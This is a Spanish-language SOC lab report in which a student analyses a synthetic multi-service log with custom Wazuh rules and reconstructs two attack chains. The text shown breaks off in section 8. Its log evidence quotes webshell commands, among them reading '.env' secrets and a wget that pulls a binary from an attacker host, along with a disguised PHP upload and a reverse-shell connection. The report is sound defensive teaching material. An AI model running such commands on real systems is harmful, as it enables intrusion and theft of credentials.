# Informe técnico — Análisis de un log multiservicio con Wazuh

**Práctica de diciembre de 2026 · Ironhack, Ciberseguridad (segunda parte)**
Autor: Volodymyr Osebchuk ([@vladibcn69-ux](https://github.com/vladibcn69-ux)) · Supervisor: David
Repositorio: `soc-log-analysis-wazuh-dic2026`

---

## 1. Resumen ejecutivo

Se ha analizado un registro de actividad de 599 líneas que recoge dos horas de funcionamiento (10 de diciembre de 2026, de 08:00 a 09:57 UTC) de cinco servicios de una misma plataforma: dos servidores web, la propia aplicación, el acceso remoto por SSH y el cortafuegos perimetral. El registro se cargó en Wazuh, un sistema de monitorización de seguridad (SIEM) de código abierto, con un juego de 59 reglas escritas para este caso. La carga generó **301 alertas**, que se han revisado una por una contrastándolas con las líneas originales del registro.

De esas 301 alertas se desprenden **16 ataques reales con impacto, 17 intentos que no causaron daño y 6 falsos positivos**, estos últimos actividad legítima de la propia organización. Dos de los ataques son cadenas completas que llegaron hasta el final. En la primera, un atacante adivinó la contraseña de la cuenta de administración, descargó la base de datos de clientes —48 210 registros—, se creó una segunda cuenta de administrador para conservar el acceso, desactivó el registro de auditoría y, veinte minutos después, volvió desde otra dirección con esa cuenta nueva y borró los registros del sistema. En la segunda, el atacante obtuvo la contraseña de una empleada probando credenciales filtradas de otros servicios, subió un fichero malicioso disfrazado de imagen de perfil, ejecutó órdenes en el servidor, leyó el fichero de configuración con las claves de la aplicación y abrió un canal de comunicación permanente hacia el exterior. A ello se suma un acceso con permisos de administrador al sistema operativo por SSH, también por contraseña adivinada.

La conclusión operativa es que **el servidor `10.10.20.15` debe darse por comprometido** y tratarse como tal: aislarlo, rotar todas las credenciales y claves que contenía, y reconstruirlo. Los dos hechos que convirtieron intentos rutinarios en incidentes graves son conocidos y corregibles: el bloqueo por intentos fallidos actuaba demasiado tarde —permitía entre ocho y diez pruebas de contraseña— y la aplicación aceptaba ficheros subidos sin comprobar su contenido real. El apartado 11 recoge las medidas propuestas, ordenadas por urgencia. El apartado 6 de `clasificacion.md` documenta además los huecos de detección encontrados en las propias reglas: varias de las cadenas se reconstruyeron gracias a las alertas que generaba la aplicación, no a las reglas de correlación, y eso es en sí mismo un resultado del ejercicio.

---

## 2. Alcance y metodología

### 2.1 Encargo

El enunciado, recibido de David el 10 de diciembre de 2026, pedía cargar un registro de distintos servicios en un sistema a elección propia y descubrir, desde la posición de analista SOC: los ataques, los falsos positivos y los intentos que no causaron daño.

**Dentro del alcance:** el fichero `datos/2026-12-10T080001Zlog25458841.txt` y los servicios que aparecen en él (Apache, Nginx, aplicación, `sshd`, cortafuegos).

**Fuera del alcance:** cualquier prueba contra sistemas reales o de terceros. El registro contiene datos sintéticos y rangos de direcciones reservados para documentación (`203.0.113.0/24`, `198.51.100.0/24`), de modo que todo el trabajo es de análisis, no de explotación.

### 2.2 Material de partida

| Dato | Valor |
|---|---|
| Fichero | `datos/2026-12-10T080001Zlog25458841.txt` |
| Líneas | 599 |
| Ventana | 2026-12-10 08:00:01Z – 09:57:19Z |
| SHA-256 | `fa321238c09e32baddf264baf6a69167e26eae31eb8ad1908338245976dd13e7` |
| Servicios | apache (264 líneas), nginx (154), aplicación (154: AUTH 76, SECURITY 60, ALERT 10, ADMIN 8), firewall (17), sshd (10) |

El fichero original no se modifica en ningún momento. Su hash se verifica en el servidor antes de cada carga; toda transformación se realiza con scripts versionados en `scripts/`.

Infraestructura que aparece en el registro: `10.10.20.15` (Apache, además SSH en el puerto 22) y `10.10.20.16` (Nginx). La red interna de puestos de trabajo es `192.168.10.0/24`.

### 2.3 Herramienta elegida

Se eligió **Wazuh 4.14.11** (SIEM/XDR de código abierto). Las razones, y las alternativas descartadas, están en `docs/decisiones.md`. En resumen: es la herramienta que mejor se ajusta al encargo porque permite escribir reglas propias con correlación entre eventos, trae el marco MITRE ATT&CK integrado y puede desplegarse completo —gestor, indexador y panel— en una sola máquina virtual del laboratorio.

### 2.4 Método de trabajo

El análisis siguió seis pasos, cada uno con su evidencia guardada en el momento:

1. **Normalización.** El registro usa un prefijo propio (hora y servicio) delante de cuatro formatos distintos —acceso web, `sshd`, pares `clave=valor` de la aplicación y cortafuegos—, que los decodificadores integrados de Wazuh no reconocen. El script `scripts/log2jsonl.py` lo convierte a JSON Lines (un evento por línea) para aprovechar el decodificador JSON integrado. Conserva la hora original en `log_time`, porque Wazuh usa por defecto la hora de ingesta, y la línea íntegra en `raw`, para poder volver siempre al original. El script **se detiene** si encuentra una línea que no reconoce: así ninguna línea se descarta en silencio.
2. **Escritura de las reglas.** 59 reglas propias en `wazuh/local_rules.xml`, todas con la etiqueta de grupo `soc_lab` (apartado 4): 51 generan alerta y 8 son estructurales.
3. **Comprobación previa sin Wazuh.** `scripts/check_rules.py` evalúa las reglas contra el JSONL y predice qué alertas deberían salir. Sirve para detectar errores antes de tocar el servidor.
4. **Carga y verificación unitaria.** Las reglas se copian a `/var/ossec/etc/rules/soc_lab_rules.xml` —fichero propio, sin tocar el `local_rules.xml` de Wazuh— y se valida la configuración con `wazuh-analysisd -t`. Cada detección dudosa se prueba línea a línea con `wazuh-logtest`.
5. **Ingesta completa (*replay*).** `scripts/replay.sh` vuelca el JSONL línea a línea en `/var/log/soc/soc.jsonl`, que el `logcollector` de Wazuh vigila. El resultado son 301 alertas del grupo `soc_lab`, exportadas a `evidencias/wazuh/alertas_replay2.jsonl`.
6. **Clasificación.** Revisión de las 301 alertas y reconstrucción de la cronología real a partir de `data.log_time`. El resultado es la tabla maestra `clasificacion.md`, base de los apartados 5 a 9 de este informe.

### 2.5 Criterio de clasificación

| Categoría | Definición aplicada |
|---|---|
| **Ataque real** | Hay evidencia de éxito o de impacto en el propio registro: inicio de sesión correcto, respuesta `200` con un tamaño anómalo, acción administrativa ejecutada, conexión saliente permitida. |
| **Intento sin daño** | Actividad claramente hostil, pero sin evidencia de éxito: respuestas `403`, `404`, `405`, `429`, `500`, paquetes descartados por el cortafuegos. |
| **Falso positivo** | La alerta es técnicamente correcta, pero la actividad es legítima o carece de riesgo: escaneos autorizados, errores de usuarios, búsquedas con palabras que disparan firmas. |

Dos principios de trabajo gobiernan la clasificación:

- **Toda conclusión se apoya en la línea original**, no solo en la alerta. El campo `raw` se conserva precisamente para eso.
- **El éxito se infiere por evidencia indirecta** cuando no hay constancia explícita: el registro no contiene los cuerpos de las respuestas, de modo que un acceso correcto se deduce del código HTTP, del tamaño de la respuesta comparado con su valor habitual y de los eventos que la propia aplicación registra.

---

## 3. Arquitectura del laboratorio

### 3.1 Componentes

| Máquina | Papel | Software |
|---|---|---|
| `wazuh-server` (VirtualBox, OVA oficial) | Servidor de seguridad | Wazuh 4.14.11 sobre Amazon Linux 2023: gestor + indexador + panel. 192.168.56.105, 8 GB de RAM, 4 CPU |
| Kali Linux (VirtualBox) | Estación del analista | Navegador hacia `https://192.168.56.105`; acceso por SSH al servidor |
| Windows 11 | Anfitrión | VirtualBox, Git, control de versiones del repositorio |

Red: `wazuh-server` tiene dos adaptadores, Host-only (`eth1`, 192.168.56.105) para el laboratorio y NAT (`eth0`) para las actualizaciones. Puertos en uso: 443 (panel), 55000 (API), 1514/1515 (agentes), 9200 (indexador).

### 3.2 Flujo de datos

```
log original (datos/)
   └─ scripts/log2jsonl.py        normaliza a JSON Lines; conserva log_time y raw
        └─ /var/log/soc/soc.jsonl     scripts/replay.sh lo rellena línea a línea
             └─ Wazuh manager          decodificador JSON + reglas propias (soc_lab_rules.xml)
                  └─ indexer ─ dashboard ◄── navegador en Kali (analista)
```

### 3.3 Decisiones de diseño

- **Wazuh mediante la OVA oficial, no instalado a mano.** La VM Ubuntu disponible era 26.04, que no figura en la lista de sistemas soportados por Wazuh 4.14; el instalador asistido falló dos veces al desplegar el panel, con reversión completa, pese a haber disco e inodos suficientes. La OVA oficial evita depender de un sistema no soportado. El historial completo de los intentos está en `Bitacora.md` (10 de diciembre) y en `docs/decisiones.md`.
- **Kali solo como puesto de análisis.** Mantiene la separación entre servidor y analista propia de un SOC real.
- **Normalización previa mediante script**, en lugar de escribir decodificadores a medida en Wazuh: es reproducible, se versiona junto al resto del trabajo y falla de forma visible ante una línea desconocida.

Evidencias de esta fase: `evidencias/preparacion/` (verificación del OVA, servicios activos, versiones, acceso al panel).

---

## 4. Detección: reglas propias

### 4.1 Por qué 59 reglas

Las reglas integradas de Wazuh están pensadas para formatos estándar y no cubren ni el formato de este registro ni los eventos propios de la aplicación. Se escribió por tanto un juego completo, organizado por familias de identificadores:

| Rango | Familia | Cubre |
|---|---|---|
| 100110–100128 | Web (Apache/Nginx) | SQLi, XSS, path traversal, LFI/RFI, SSTI, Log4Shell, inyección de comandos, SSRF, redirección abierta, sondeo de ficheros sensibles, agentes de herramientas de escaneo |
| 100130, 100200, 100210–100222 | Autenticación | Fallos y éxitos, fuerza bruta, credential stuffing, password spraying, sesiones concurrentes, bloqueo de cuentas, fatiga de MFA, toma de cuenta tras fuerza bruta |
| 100230–100237, 100240 | Aplicación | Eventos de seguridad propios: inyección detectada, subida sospechosa, BOLA/IDOR, descarga anómala, alerta genérica de la aplicación |
| 100250–100255 | Administración | Exportación de usuarios, creación de cuentas, cambios de configuración, desactivación de auditoría, purga de registros, acción administrativa desde IP externa |
| 100300–100304 | SSH | Contraseña fallida, usuario inexistente, fuerza bruta, acceso correcto, acceso de `root` |
| 100320–100324 | Cortafuegos | Paquete bloqueado, conexión saliente permitida a puertos típicos de shell inversa, barrido de puertos |

A estas seis familias se suman **ocho reglas estructurales de nivel 0**, que no generan alerta: `100100` ancla el decodificador JSON y valida que el evento trae hora y categoría, `100130` agrupa los eventos de la aplicación, y las seis restantes encabezan cada familia. Sirven de padre a las demás y son las que hacen posible la correlación. En total, **59 reglas, de las cuales 51 producen alerta**.

Tres criterios guiaron la escritura:

1. **Distinguir el intento del éxito.** Una misma técnica genera reglas de distinto nivel según el código de respuesta: una inyección SQL con `403` no es lo mismo que la misma inyección con `200` y una respuesta del doble de tamaño. Esta distinción es la que después permite separar ataques reales de intentos sin daño.
2. **Correlacionar, no solo detectar.** Las reglas 100210 (acceso correcto desde una IP con fuerza bruta previa), 100212 (fuerza bruta), 100214 (password spraying), 100217 (fatiga de MFA), 100301/100303 (SSH) y 100324 (barrido de puertos) relacionan varios eventos entre sí; son las que convierten una lista de alertas sueltas en una cadena de ataque.
3. **Etiquetar con MITRE ATT&CK.** 223 de las 301 alertas llevan táctica y técnica asignadas, lo que permite usar el módulo MITRE del panel como vista de conjunto.

### 4.2 Cuatro obstáculos técnicos y cómo se resolvieron

El trabajo de afinado dejó cuatro hallazgos que merecen quedar documentados, porque no son evidentes y cualquiera que escriba reglas para Wazuh se los encontrará.

**Campos estáticos.** Wazuh reserva ciertos nombres de campo (`srcip`, `dstip`, `action`, `user`, `url`, `status`…) y los trata de forma especial. Usarlos dentro de un elemento `<field>` hace que el gestor rechace la regla: *«Failure to read rule 100126. Field 'srcip' is static»*. La solución fue que el conversor añadiera campos propios para lo que se necesitaba comparar —`src_scope`, `dst_scope` (interno/externo), `admin_action`, `username`— y usar `<same_srcip />` para la correlación por dirección de origen. Evidencia: `evidencias/wazuh/2026-12-11_volodymyr_wazuh-error-campo-estatico.png`.

**Entidades XML sin decodificar.** El analizador de reglas de Wazuh **no** convierte `&lt;` en `<`. Una expresión regular escrita como `&lt;script` no coincide nunca con una carga útil real. El síntoma fue silencioso y por eso peligroso: siete de los catorce eventos de XSS, justamente los que usaban `<script>`, no generaban alerta alguna. Se corrigió usando los códigos hexadecimales `\x3c` y `\x26`. El mismo problema afectaba a la regla 100123 (redirección abierta) con `&amp;`.

**Correlación que nunca se evalúa.** La regla 100217 (fatiga de MFA) tenía `if_matched_sid` pero no `if_sid`. En ese caso Wazuh la cuelga de la propia regla del historial y solo la evalúa sobre los eventos de esa regla, de modo que nunca llegaba a examinar el evento de aprobación que debía dispararla. Se resolvió creando una regla padre explícita, la 100222 («MFA aprobado»), y colgando 100217 de ella.

**Correlación mal planteada.** La regla 100210 (acceso correcto tras fuerza bruta) no disparaba. Se rediseñó siguiendo el patrón de la propia regla 40112 de Wazuh: evento de éxito como padre (`if_sid=100220`), alerta previa de fuerza bruta como condición (`if_matched_sid=100212`) y `<same_srcip />`, sin `frequency`. Tras el cambio disparó correctamente en dos direcciones distintas.

Un quinto detalle, menor pero relevante para la comprobación previa: entre reglas hermanas, **Wazuh evalúa primero las de nivel más alto**, no las que aparecen antes en el fichero. `check_rules.py` ordenaba por posición y por eso sus predicciones no coincidían con la realidad. Corregido el orden, la comprobación previa y el resultado real coinciden exactamente.

### 4.3 Verificación

Cada corrección se verificó en dos niveles antes de dar las reglas por buenas:

- **Unitaria,** con `wazuh-logtest` sobre las líneas concretas: 100210 disparando en dos direcciones, 100217 sobre el evento de aprobación de MFA y las tres variantes de XSS, incluida la de `<script>` (`evidencias/wazuh/2026-12-11_volodymyr_wazuh-logtest-correlacion-ok.png`).
- **De conjunto,** repitiendo la carga completa: la primera pasada, con las reglas sin corregir, produjo 291 alertas; la segunda, 301. La diferencia se explica exactamente: 7 alertas de XSS recuperadas, 2 de toma de cuenta (100210) y 1 de fatiga de MFA (100217).

---

## 5. Resultados

### 5.1 Volumen y distribución

La carga del registro produjo **301 alertas** del grupo `soc_lab` a partir de 599 líneas. Participan **51 direcciones de origen distintas**.

Por nivel de severidad de Wazuh:

| Nivel | Alertas | Lectura |
|---|---|---|
| 12 – 14 | 24 | Incidentes graves: compromiso confirmado, purga de registros, canal C2 |
| 7 – 11 | 196 | Actividad hostil relevante: escaneos, inyecciones, fuerza bruta |
| 3 – 6 | 81 | Contexto: fallos de autenticación sueltos, paquetes bloqueados |

Por servicio de origen: aplicación 126, Apache 110, Nginx 38, cortafuegos 17, `sshd` 10.

Las diez reglas más disparadas:

| Alertas | Regla | Descripción |
|---|---|---|
| 75 | 100127 | Agente de usuario de herramienta de ataque o escaneo |
| 37 | 100237 | Evento de seguridad de la aplicación |
| 23 | 100211 | Inicio de sesión fallido |
| 14 | 100120 | Posible XSS |
| 14 | 100321 | Paquete bloqueado por el cortafuegos |
| 13 | 100232 | Ataque de inyección detectado por la aplicación |
| 10 | 100118 | Posible inyección SQL |
| 10 | 100240 | Alerta propia de la aplicación |
| 9 | 100124 | Sondeo de ficheros sensibles |
| 9 | 100121 | Path traversal / LFI |

El perfil es el habitual de un servicio expuesto a Internet: una base ancha de reconocimiento automatizado y, encima, un número pequeño de acciones con impacto real. Lo importante del ejercicio es precisamente que esas pocas acciones graves —24 alertas de nivel 12 o superior sobre 301— no queden sepultadas bajo el ruido.

### 5.2 Vista MITRE ATT&CK

De las 301 alertas, 223 llevan técnica MITRE asignada. Por táctica:

| Táctica | Alertas |
|---|---|
| Discovery | 98 |
| Initial Access | 62 |
| Credential Access | 54 |
| Persistence | 7 |
| Defense Evasion | 6 |
| Privilege Escalation | 4 |
| Execution | 4 |
| Command and Control | 1 |
| Exfiltration | 1 |

Técnicas más frecuentes: *Network Service Discovery* (77), *Exploit Public-Facing Application* (58), *Brute Force* (36), *File and Directory Discovery* (21), *Password Guessing* (10), *Multi-Factor Authentication Request Generation* (8).

La forma de esta distribución es la propia de un ataque que **llegó hasta el final**: la mayor parte del volumen está en las fases iniciales —descubrimiento, acceso inicial, robo de credenciales—, pero existen alertas, pocas y muy graves, en persistencia, evasión, mando y control y exfiltración. Un solo evento de *Command and Control* y uno de *Exfiltration* bastan para cambiar por completo la valoración del incidente.

### 5.3 Resultado de la clasificación

| Clasificación | Nº | Identificadores |
|---|---|---|
| Ataque real | 16 | R-01 … R-16 |
| Intento sin daño | 17 | I-01 … I-17 |
| Falso positivo | 6 | F-01 … F-06 |

El detalle completo, incidente por incidente y con las reglas que lo sustentan, está en `clasificacion.md`. Los apartados siguientes desarrollan las dos cadenas principales (6 y 7), el resto de ataques reales (8) y los falsos positivos (9).

Evidencias de este apartado: `evidencias/wazuh/overview-threat-hunting-301.png` (vista de conjunto), `evidencias/wazuh/discover-301-soc_lab.png` (las 301 alertas indexadas) y `evidencias/wazuh/mitre-attack-dashboard.png` (tácticas y técnicas).

---

## 6. Cadena de ataque A — toma del panel de administración

**Incidentes R-01 y R-02. Clasificación: ataque real, impacto crítico.**

### 6.1 Qué ocurrió, en una frase

Una dirección externa adivinó por fuerza bruta la contraseña de la cuenta `admin`, esperó una hora, volvió con un navegador normal, se llevó la base de datos de clientes, se creó una segunda cuenta de administrador, apagó la auditoría y, veinte minutos más tarde, otra dirección entró con esa cuenta nueva y purgó los registros.

### 6.2 Cronología

| Hora (UTC) | Origen | Hecho | Evidencia en el registro |
|---|---|---|---|
| 08:34:01–08:34:10 | 203.0.113.250 | 10 intentos de inicio de sesión contra Nginx, uno por segundo, con el agente de usuario `Hydra` | `POST /login` → `401`, 812 bytes, ×10 |
| 08:34:11 | — | La aplicación detecta la fuerza bruta | `ALERT event=BRUTE_FORCE failures=10 window=10s` |
| **08:34:13** | 203.0.113.250 | **Undécimo intento: acierto** | `POST /login` → `200`, 5 210 bytes |
| **08:34:14** | 203.0.113.250 | **Cuenta `admin` comprometida** | `AUTH user=admin result=SUCCESS method=password` |
| 08:45:01–08:45:09 | 203.0.113.250 | Segunda oleada contra Apache; esta vez el límite de peticiones actúa | 5 × `401`, luego `429`; `AUTH result=BLOCKED reason=rate_limit` |
| 08:58:01–08:58:05 | 203.0.113.250 | Tercera oleada, bloqueada desde el primer intento | 3 × `429`; `ALERT event=BRUTE_FORCE action=BLOCK` |
| 09:34:01 | 203.0.113.250 | **Vuelve con navegador**, no con herramienta | `GET /admin` → `200`, 11 982 bytes, agente `Mozilla/5.0` |
| 09:34:04 | 203.0.113.250 | Revisa el listado de usuarios | `GET /admin/users` → `200`, 9 821 bytes |
| **09:34:07–09:34:08** | 203.0.113.250 | **Exporta la base de clientes** | `GET /admin/users/export?format=csv` → `200`, **5 832 110 bytes**; `ADMIN action=export_users rows=48210 result=SUCCESS` |
| **09:34:13–09:34:14** | 203.0.113.250 | **Crea una cuenta de administrador** | `POST /admin/users/create` → `200`; `ADMIN action=create_user user=support_svc role=admin result=SUCCESS` |
| **09:34:17–09:34:18** | 203.0.113.250 | **Desactiva la auditoría** | `POST /admin/settings` → `200`; `ADMIN action=change_settings setting=audit_log value=disabled` |
| **09:55:01** | 198.51.100.250 | **Otra dirección entra con la cuenta recién creada** | `AUTH user=support_svc result=SUCCESS method=password` |
| 09:55:04 | 198.51.100.250 | Abre la vista de registros | `GET /admin/logs` → `200`, 12 821 bytes |
| **09:55:07–09:55:08** | 198.51.100.250 | **Purga los registros** | `POST /admin/logs/purge` → `200`; `ADMIN action=purge_logs user=support_svc result=SUCCESS` |

### 6.3 Análisis

**El cambio de herramienta marca el cambio de fase.** Entre las 08:34 y las 08:58 el agente de usuario es `Hydra`: un proceso automático probando contraseñas. A las 09:34 la misma dirección vuelve con `Mozilla/5.0` y navega en orden —panel, listado, exportación— con pausas de tres a seis segundos entre peticiones. Es una persona sentada delante del navegador, no un script. El ataque pasó de automatizado a manual, que es justo el momento en que deja de ser ruido y empieza a tener consecuencias.

**La hora de diferencia no es casual.** El acceso se consigue a las 08:34 y no se usa hasta las 09:34. Ese intervalo es el que separa «conseguir la credencial» de «explotarla», y es también la ventana en la que un SOC todavía puede cortar el incidente: la alerta de fuerza bruta existía desde las 08:34:11.

**El límite de peticiones funcionó, pero tarde.** A las 08:45 y 08:58 el control bloquea a la misma dirección en el quinto intento y luego en el primero. Es decir, el mecanismo existe y es eficaz. Lo que falló es el umbral de la primera oleada: diez intentos consecutivos contra la misma cuenta fueron suficientes para acertar antes de que el control actuara.

**La cuenta es el hilo, no la dirección IP.** R-01 y R-02 ocurren desde direcciones distintas, y nada en la red las relaciona. Lo que las une es `support_svc`: una cuenta que no existía antes de las 09:34:14, que fue creada desde 203.0.113.250 y que se usa veinte minutos después desde 198.51.100.250. Esa secuencia solo tiene una lectura razonable: el mismo actor, o dos actores coordinados, usando infraestructura distinta para cada fase.

**El orden de las acciones es de manual.** Recolección (exportar los datos), persistencia (crear una cuenta propia con rol de administrador), evasión (apagar la auditoría) y, por último, limpieza (purgar los registros) desde otra dirección. Las cuatro fases en menos de media hora de actividad efectiva.

**Un detalle que conviene señalar:** la auditoría se desactiva a las 09:34:18, pero el registro que estamos analizando siguió recogiendo eventos `ADMIN` posteriores —la propia purga de las 09:55:08 quedó anotada—. Es decir, la desactivación afectó a la auditoría interna de la aplicación, no a esta fuente de registro. Si ambas hubieran sido la misma, la última parte de la cadena habría desaparecido y el incidente se habría reconstruido a medias. Es un argumento práctico a favor de enviar los registros fuera del sistema que los genera.

### 6.4 Impacto

- **Confidencialidad:** exportación completa de la base de usuarios, 48 210 registros, 5,8 MB.
- **Integridad:** creación de una cuenta de administrador no autorizada (`support_svc`), que sigue activa salvo que se elimine expresamente.
- **Trazabilidad:** auditoría desactivada y registros purgados; cualquier actividad posterior del atacante dentro de la aplicación es, por definición, invisible.

### 6.5 Qué detectó Wazuh y qué no

Dispararon: 100127 (agente de herramienta de ataque), 100240 (alertas propias de la aplicación), 100219 (bloqueo por límite de peticiones), 100254 (acción administrativa desde dirección externa), 100253 (creación de cuenta de administrador), 100251 (auditoría desactivada) y 100252 (purga de registros, nivel 14).

No disparó lo que debería haber sido la alerta clave: **100210, «acceso correcto desde una dirección con fuerza bruta previa»**. El motivo no es un fallo de la regla sino una carencia de la fuente: la aplicación registró los diez fallos como respuestas web `401`, pero no generó eventos `AUTH ... result=FAIL`. Sin esos eventos no se forma el historial que 100210 necesita, y el éxito de las 08:34:14 llegó al analista solo a través de la alerta genérica de la aplicación (100240). La mejora propuesta —correlacionar una ráfaga de `401` sobre `/login` con el siguiente `AUTH SUCCESS` desde la misma dirección— figura en el apartado 11.

Tampoco se generó alerta por el inicio de sesión de `support_svc` desde una dirección nunca vista: la purga se detectó, pero el acceso previo que la hizo posible pasó inadvertido.

### 6.6 Evidencias

`evidencias/wazuh/cadena-a-discover-28-alertas.png` y `cadena-a-discover-28-alertas-scroll.png` (28 alertas asociadas a las dos direcciones, con hora original, regla y nivel).

---

## 7. Cadena de ataque B — de credenciales robadas a canal de mando y control

**Incidentes R-03 y R-04. Clasificación: ataque real, impacto crítico.**

### 7.1 Qué ocurrió, en una frase

Una dirección externa probó credenciales de doce usuarios distintos hasta acertar con dos; ocho minutos después, otra dirección entró con una de esas cuentas, subió una webshell disfrazada de imagen de perfil, ejecutó órdenes en el servidor, leyó el fichero de configuración y dejó abierta una conexión hacia el exterior.

### 7.2 Cronología

| Hora (UTC) | Origen | Hecho | Evidencia en el registro |
|---|---|---|---|
| 09:16:01–09:16:46 | 198.51.100.77 | Prueba 12 usuarios distintos, un intento por usuario, cada 4 s | `POST /login` alternando `401` y `200`; `AUTH ... result=FAIL` ×10 |
| **09:16:18** | 198.51.100.77 | **Acierto con `marta`** | `POST /login` → `200`, 5 210 bytes; `AUTH user=marta result=SUCCESS` |
| **09:16:30** | 198.51.100.77 | **Acierto con `raul`** | `AUTH user=raul result=SUCCESS` |
| 09:16:51 | — | La aplicación clasifica el patrón correctamente | `ALERT event=CREDENTIAL_STUFFING distinct_users=12 failures=10 window=60s` |
| **09:24:01** | 203.0.113.77 | **Otra dirección entra como `marta`** | `AUTH user=marta result=SUCCESS method=password` |
| 09:24:04 | 203.0.113.77 | Abre su perfil | `GET /profile` → `200`, 5 122 bytes |
| **09:24:07–09:24:08** | 203.0.113.77 | **Sube un fichero ejecutable disfrazado de imagen** | `POST /profile/avatar` → `200`; `SECURITY event=SUSPICIOUS_UPLOAD filename="avatar.php.jpg" content_type=image/jpeg magic="<?php"` |
| 09:24:13 | 203.0.113.77 | Comprueba que la webshell funciona | `GET /uploads/avatars/avatar.php.jpg?c=id` → `200`, **54 bytes** |
| 09:24:16 | 203.0.113.77 | Reconoce el sistema | `?c=uname%20-a` → `200`, **121 bytes** |
| **09:24:19–09:24:20** | 203.0.113.77 | **Lee el fichero de configuración de la aplicación** | `?c=cat%20..%2F..%2F..%2F.env` → `200`, **1 422 bytes**; `SECURITY event=WEBSHELL severity=CRITICAL` |
| 09:24:25 | 203.0.113.77 | Descarga un binario al servidor | `?c=wget%20http%3A%2F%2F203.0.113.77%2Fm%20-O%20%2Ftmp%2Fm` → `200`, 0 bytes |
| **09:24:31** | 10.10.20.15 → 203.0.113.77 | **El cortafuegos permite la conexión saliente** | `firewall ALLOW src=10.10.20.15 dst=203.0.113.77 proto=TCP dport=4444` |

### 7.3 Análisis

**No es fuerza bruta, es credential stuffing, y eso explica por qué no se bloqueó nada.** El patrón es inconfundible: doce usuarios distintos, un único intento por cuenta, un intento cada cuatro segundos. Los contadores de bloqueo de cuenta cuentan fallos *por cuenta*, y ninguna cuenta llegó a dos fallos. El control de bloqueo, que a las 09:49 bloqueó correctamente a un usuario legítimo que olvidó su contraseña (F-03), fue ciego ante un ataque que comprometió dos cuentas reales. La detección llegó por la alerta de la aplicación, que sí agrega por dirección de origen.

**Dos cuentas comprometidas, una usada.** `marta` y `raul` caen a las 09:16. Solo `marta` se utiliza después. `raul` quedó disponible para un uso posterior que el registro no alcanza a cubrir, y por eso ambas cuentas deben tratarse igual en la respuesta.

**El cambio de dirección es deliberado.** La contraseña se obtiene desde 198.51.100.77 y se usa desde 203.0.113.77, ocho minutos más tarde. Separar la infraestructura de recolección de la de explotación es práctica habitual, tanto cuando hay reventa de credenciales como cuando un mismo grupo compartimenta sus fases.

**La subida pasó el filtro por un error de diseño clásico.** El fichero se llama `avatar.php.jpg` y se declara como `image/jpeg`, pero sus primeros bytes son `<?php`. La aplicación validó la extensión final y el tipo declarado por el cliente, no el contenido real. Y, además, guardó el fichero en un directorio donde el servidor web ejecuta PHP. Las dos cosas juntas convierten una foto de perfil en ejecución remota de código.

**Los tamaños de respuesta reconstruyen la sesión sin necesidad de ver los cuerpos.** 54 bytes para `id` (una línea de salida), 121 para `uname -a` (algo más larga), **1 422 para `cat ../../../.env`** —un fichero de configuración real, con credenciales de base de datos, claves de API y secretos de sesión— y 0 bytes para el `wget`, que no imprime nada porque escribe en disco. La progresión es la de un atacante que comprueba, reconoce, roba y luego se instala.

**El cortafuegos cierra la cadena.** A las 09:24:31 el servidor `10.10.20.15` abre una conexión *saliente* al puerto 4444 de la misma dirección desde la que llegó el ataque. El puerto 4444 es el predeterminado de Metasploit para shells inversas. Este evento es, en todo el registro, **la única conexión saliente permitida hacia una dirección externa**: en el intento de Log4Shell de las 09:05 (I-05) no hubo ninguna salida hacia el servidor del atacante, y precisamente por eso aquel se clasificó como intento sin daño y este como compromiso confirmado. Un solo evento de cortafuegos cambia la clasificación de toda la cadena.

**Treinta segundos.** Desde la subida del fichero (09:24:07) hasta el canal de mando y control (09:24:31) transcurren veinticuatro segundos. Ninguna respuesta manual llega a tiempo en esa ventana: la contención tiene que ser automática o preventiva.

### 7.4 Impacto

- **Ejecución remota de código** en `10.10.20.15` con los permisos del servidor web.
- **Robo de secretos:** el contenido de `.env` debe considerarse comprometido en su totalidad: credenciales de base de datos, claves de API y secretos de firma de sesión.
- **Persistencia y mando:** un binario descargado en `/tmp/m` y un canal saliente establecido.
- **Dos cuentas de usuario comprometidas** (`marta`, `raul`).

El servidor `10.10.20.15` no puede considerarse recuperable mediante limpieza: hay que reconstruirlo y rotar todo lo que contenía.

### 7.5 Qué detectó Wazuh y qué no

Dispararon: 100211 y 100212 (fallos y patrón de fuerza bruta), 100210 (acceso correcto tras actividad previa desde la misma dirección), 100240 (alerta de la aplicación), 100231 ×2 (subida sospechosa y webshell), 100122 (el `cat ../../../.env` viaja dentro de la URL y encaja con la regla de path traversal) y 100322 (conexión saliente a puerto típico de shell inversa, nivel 13).

No disparó ninguna alerta por el hecho más revelador de toda la cadena: **`marta` inicia sesión desde 203.0.113.77 ocho minutos después de que su contraseña se comprometiera desde 198.51.100.77**, y no existe ninguna regla que compare la dirección de un inicio de sesión con las anteriores de esa misma cuenta. Tampoco hay regla web que vigile peticiones a `/uploads/*.php*`: las órdenes `?c=` de la webshell se vieron únicamente por los eventos que generó la aplicación. Ambas carencias se recogen en el apartado 11.

### 7.6 Evidencias

`evidencias/wazuh/cadena-b-discover-16-alertas.png` y `cadena-b-discover-16-alertas-scroll.png` (16 alertas de las tres direcciones implicadas, ordenadas por hora original).

---

## 8. Otros hallazgos

Además de las dos cadenas, el registro contiene otros catorce ataques con evidencia de éxito. Se agrupan aquí por naturaleza; el detalle completo está en `clasificacion.md`.

### 8.1 Acceso de administrador al sistema operativo (R-05)

A las 09:18, la dirección 203.0.113.66 realiza nueve intentos de autenticación por SSH contra `10.10.20.15` alternando los usuarios `root` y `oracle`, y a las 09:18:20 obtiene `Accepted password for root`. Veinte segundos, nueve intentos y acceso con el máximo privilegio al mismo servidor que ya estaba comprometido por la cadena B.

Dos conclusiones: el servicio SSH **acepta autenticación por contraseña para `root`**, y no existe ningún mecanismo que frene los intentos repetidos. Es la carencia más barata de corregir de todo el informe.

### 8.2 Otras cuentas comprometidas por fuerza bruta (R-06, R-07, R-08)

| Incidente | Hora | Origen | Cuenta | Observación |
|---|---|---|---|---|
| R-06 | 08:02 | 172.16.50.21 | `admin` | Ocho fallos y acierto; acto seguido `GET /admin` con `200`. **Origen interno**, pero fuera de la red de puestos (`192.168.10.0/24`) |
| R-07 | 08:12 | 203.0.113.120 | `administrator` | Nueve fallos y acierto |
| R-08 | 08:21 / 09:38 | 203.0.113.170 | `guest` | Ocho fallos y acierto; a las 09:38 recorre `/api/orders/10040` a `10047`, todos `200`, y la aplicación marca `owner_mismatch=8` |

